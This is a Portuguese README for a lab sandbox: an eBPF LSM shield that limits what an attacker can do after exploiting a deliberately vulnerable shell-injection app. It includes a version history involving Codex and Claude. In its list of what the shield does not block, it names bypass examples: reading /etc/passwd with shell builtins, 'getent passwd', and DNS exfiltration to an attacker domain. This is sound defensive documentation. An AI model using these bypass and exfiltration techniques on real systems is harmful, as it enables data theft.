# lab-sandbox

Escudo (upatch) para a app propositadamente vulnerável `target/app.py`. Não corrige a
injecção: limita o que um atacante consegue fazer depois de a explorar.

## Como foi feito

| Versão | Autor | Resultado |
|---|---|---|
| 1 | Codex | Compilou. O verificador do kernel recusou: ponteiro `bprm->mm` possivelmente nulo (o compilador relia-o depois do teste). |
| 2 | Codex | Erro 1 corrigido. Recusado outra vez: `file_permission` não pode ser `lsm.s` (sleepable). |
| 3 | Codex | **Carregou** (assinado, verificado, medido no TPM), mas **não bloqueava nada**: nunca reconhecia a app. Ver `historico/codex-v3.bpf.c`. |
| 4 | Claude | Reconhecimento da app corrigido. Retiradas regras que partiriam a app. |
| 5 | Claude | Os testes apanharam um falso positivo: o `/lookup` de nomes reais (DNS) deixava de funcionar. Corrigido. |

Resultados de cada volta em [`results/voltas/`](../../results/voltas/) e os finais em [`results/final/`](../../results/final/).

## O que mudou da v3 do Codex para a final

- **Reconhecimento:** a v3 lia o `argv` em `bprm_check_security`, antes de o novo `argv`
  existir em memória, por isso nunca encontrava `target/app.py`. A versão final marca o
  processo em `socket_bind`, quando ele abre a porta 8080, e confirma aí que o `argv[1]`
  é `target/app.py`. Os filhos herdam a marca (`task_alloc`).
- **`socket_sendmsg`:** a v3 recusava todos os envios, o que partiria as respostas HTTP
  se a app alguma vez fosse reconhecida. Agora só verifica envios com destino explícito.
- **Escritas:** a v3 recusava escritas em qualquer ficheiro, incluindo o pipe por onde o
  `getent` devolve o resultado à app. Agora só se aplica a ficheiros normais.
- **`file_mprotect`:** removido. Não protegia nada de relevante neste cenário e arriscava
  partir o Python.
- **DNS:** só o resolver local (`127.0.0.53:53`, UDP) e AF_UNIX.

## O que bloqueia (processo marcado e filhos)

- Executar qualquer coisa além de `/bin/sh` e `/usr/bin/getent` (`EACCES`).
- Criar, apagar, renomear ou ligar ficheiros, ou escrever em ficheiros normais,
  excepto `lab-app.log`.
- Criar sockets de rede, excepto UDP para o DNS local. Ligar ou enviar para qualquer
  destino que não seja o DNS local ou AF_UNIX.

## O que NÃO bloqueia

- **Ler ficheiros com builtins da shell** (`while read ... < /etc/passwd`). A app precisa
  da shell, e a shell lê ficheiros sem executar nada.
- **Ler dados com o `getent`** (`getent passwd`). É um binário permitido; a regra olha
  para o caminho, não para os argumentos.
- **Exfiltração por DNS** (`getent hosts <dados>.dominio-do-atacante`). O DNS é preciso
  para o uso legítimo.
- A marca só é posta quando a app abre a porta: o arranque do Python não está coberto.
- A excepção do log é pelo nome do ficheiro (`lab-app.log` em qualquer pasta com
  permissão de escrita).

A única correcção real é tirar o `shell=True` da app. O escudo serve para ganhar tempo
até essa correcção chegar.

## Custo

Sem diferença mensurável em 300 pedidos: `/health` 0,37 ms com e sem escudo; `/lookup`
2,81 ms antes e 2,22 ms depois (variação normal entre execuções).
